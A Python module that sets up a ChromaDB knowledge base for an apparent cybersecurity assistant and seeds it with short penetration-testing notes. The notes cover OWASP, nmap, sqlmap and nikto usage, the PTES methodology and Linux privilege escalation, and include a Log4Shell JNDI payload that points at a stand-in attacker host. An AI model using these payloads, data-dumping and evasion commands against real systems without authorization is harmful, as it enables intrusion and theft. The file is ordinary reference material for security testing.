"""
Knowledge base setup using ChromaDB for RAG (Retrieval Augmented Generation)
"""
try:
    import chromadb
    CHROMADB_AVAILABLE = True
except ImportError:
    CHROMADB_AVAILABLE = False

from typing import List
import os


class KnowledgeBase:
    """
    Manages ChromaDB vector database for cybersecurity knowledge
    Handles document embedding and retrieval
    """
    
    def __init__(self, host: str = "localhost", port: int = 8001):
        """
        Initialize ChromaDB client
        
        Args:
            host: ChromaDB server host
            port: ChromaDB server port
        """
        if not CHROMADB_AVAILABLE:
            print("⚠ ChromaDB not available. Knowledge base features disabled.")
            self.client = None
            self.collection = None
            return
        
        try:
            # Connect to ChromaDB server
            self.client = chromadb.HttpClient(host=host, port=port)
            self.collection = None
            self._initialize_collection()
        except Exception as e:
            print(f"⚠ ChromaDB connection failed: {e}. Using in-memory database.")
            # Fallback to in-memory database
            try:
                self.client = chromadb.Client()
                self._initialize_collection()
            except Exception as e2:
                print(f"⚠ ChromaDB in-memory also failed: {e2}")
                self.client = None
                self.collection = None
    
    def _initialize_collection(self):
        """Initialize or get the cybersecurity collection"""
        try:
            self.collection = self.client.get_or_create_collection(
                name="cybersecurity_kb",
                metadata={"description": "Cybersecurity knowledge base"}
            )
        except Exception as e:
            print(f"Error initializing collection: {e}")
    
    def add_documents(self, documents: List[dict]):
        """
        Add documents to the knowledge base
        
        Args:
            documents: List of dicts with 'id', 'content', and 'metadata'
        """
        if not self.collection:
            return
        
        try:
            ids = [doc['id'] for doc in documents]
            texts = [doc['content'] for doc in documents]
            metadatas = [doc.get('metadata', {}) for doc in documents]
            
            self.collection.add(
                ids=ids,
                documents=texts,
                metadatas=metadatas
            )
            print(f"✓ Added {len(documents)} documents to knowledge base")
        except Exception as e:
            print(f"Error adding documents: {e}")
    
    def search(self, query: str, n_results: int = 5) -> List[str]:
        """
        Search the knowledge base for relevant documents
        
        Args:
            query: Search query
            n_results: Number of results to return
            
        Returns:
            List of relevant document snippets
        """
        if not self.collection:
            return []
        
        try:
            results = self.collection.query(
                query_texts=[query],
                n_results=min(n_results, 5)
            )
            
            if results and results['documents']:
                return results['documents'][0]
            return []
        except Exception as e:
            print(f"Error searching knowledge base: {e}")
            return []
    
    def load_default_knowledge(self):
        """Load default cybersecurity knowledge into the base"""
        documents = [
            {
                "id": "owasp_top10_1",
                "content": "OWASP Top 10 2023: 1. Broken Access Control - Failure to properly enforce authorization. 2. Cryptographic Failures - Exposure of sensitive data. 3. Injection - SQL, NoSQL, Command injection attacks. 4. Insecure Design - Missing security controls. 5. Security Misconfiguration - Weak defaults. 6. Vulnerable Components - Using libraries with known CVEs. 7. Authentication Failures - Weak authentication mechanisms. 8. Software/Data Integrity - Insecure updates and CI/CD. 9. Logging/Monitoring - Insufficient logging. 10. SSRF - Server-Side Request Forgery attacks.",
                "metadata": {"type": "owasp", "version": "2023"}
            },
            {
                "id": "kali_nmap_1",
                "content": "Nmap network scanning: nmap -sV scans for service versions, nmap -O detects OS, nmap -A enables OS detection and service version detection, nmap -sA tests firewall rules, nmap -sU for UDP scanning, nmap -p- scans all 65535 ports. Common flags: -v verbose, -oG output greppable format, -f fragment packets, -D use decoys.",
                "metadata": {"type": "tool", "tool_name": "nmap"}
            },
            {
                "id": "kali_sqlmap_1",
                "content": "SQLMap automated SQL injection tool: sqlmap -u 'url' detects SQL injection, sqlmap --forms auto-fills form parameters, sqlmap -q quiet output, sqlmap --batch non-interactive mode, sqlmap --dbs enumerate databases, sqlmap -D database --tables list tables, sqlmap --dump extract data. Use --risk 1-3 and --level 1-5 for granular testing.",
                "metadata": {"type": "tool", "tool_name": "sqlmap"}
            },
            {
                "id": "kali_nikto_1",
                "content": "Nikto web server scanner: nikto -h target.com scans for web vulnerabilities, nikto -p 8080 specifies port, nikto -o output.html HTML report, nikto -Tuning x skips slow tests, nikto -evasion u uses URL encoding for evasion. Detects outdated software, dangerous files, CGI issues.",
                "metadata": {"type": "tool", "tool_name": "nikto"}
            },
            {
                "id": "pentest_methodology_1",
                "content": "Penetration Testing Methodology (PTES): 1. Pre-engagement & Scoping - define scope and rules of engagement. 2. Reconnaissance - passive info gathering. 3. Scanning & Enumeration - active probing. 4. Vulnerability Analysis - identify weaknesses. 5. Exploitation - attempt to gain access. 6. Post-Exploitation - escalate privileges, maintain access. 7. Reporting - document findings with impact and remediation.",
                "metadata": {"type": "methodology", "framework": "ptes"}
            },
            {
                "id": "cve_example_1",
                "content": "CVE-2021-44228 Log4Shell: Critical RCE vulnerability in Apache Log4j. Affects versions < 2.17.0. Exploitation: ${jndi:ldap://attacker.com/a}. Impact: Remote code execution on vulnerable systems. Remediation: Upgrade to Log4j 2.17.0 or later.",
                "metadata": {"type": "cve", "cvss_score": "10.0"}
            },
            {
                "id": "web_app_sec_1",
                "content": "Web Application Security Testing: Test for XSS, CSRF, SQL Injection, Authentication bypass, Path traversal, File upload vulnerabilities, XXE, Deserialization flaws. Use Burp Suite for intercepting requests, OWASP ZAP for scanning. Always test with proper authorization.",
                "metadata": {"type": "technique", "category": "web"}
            },
            {
                "id": "linux_priv_esc_1",
                "content": "Linux Privilege Escalation: Check sudo privileges (sudo -l), SUID binaries (find / -perm -4000 2>/dev/null), kernel exploits, weak file permissions, cron jobs, shared libraries, PATH manipulation, capability binaries (getcap). Tools: LinEnum, pspy, linenum.sh",
                "metadata": {"type": "technique", "category": "linux"}
            }
        ]
        
        self.add_documents(documents)


# Initialize global knowledge base instance
try:
    kb = KnowledgeBase(
        host=os.getenv("CHROMA_HOST", "localhost"),
        port=int(os.getenv("CHROMA_PORT", "8001"))
    )
    if kb.collection:
        kb.load_default_knowledge()
except Exception as e:
    print(f"Warning: Could not initialize knowledge base: {e}")
    kb = None
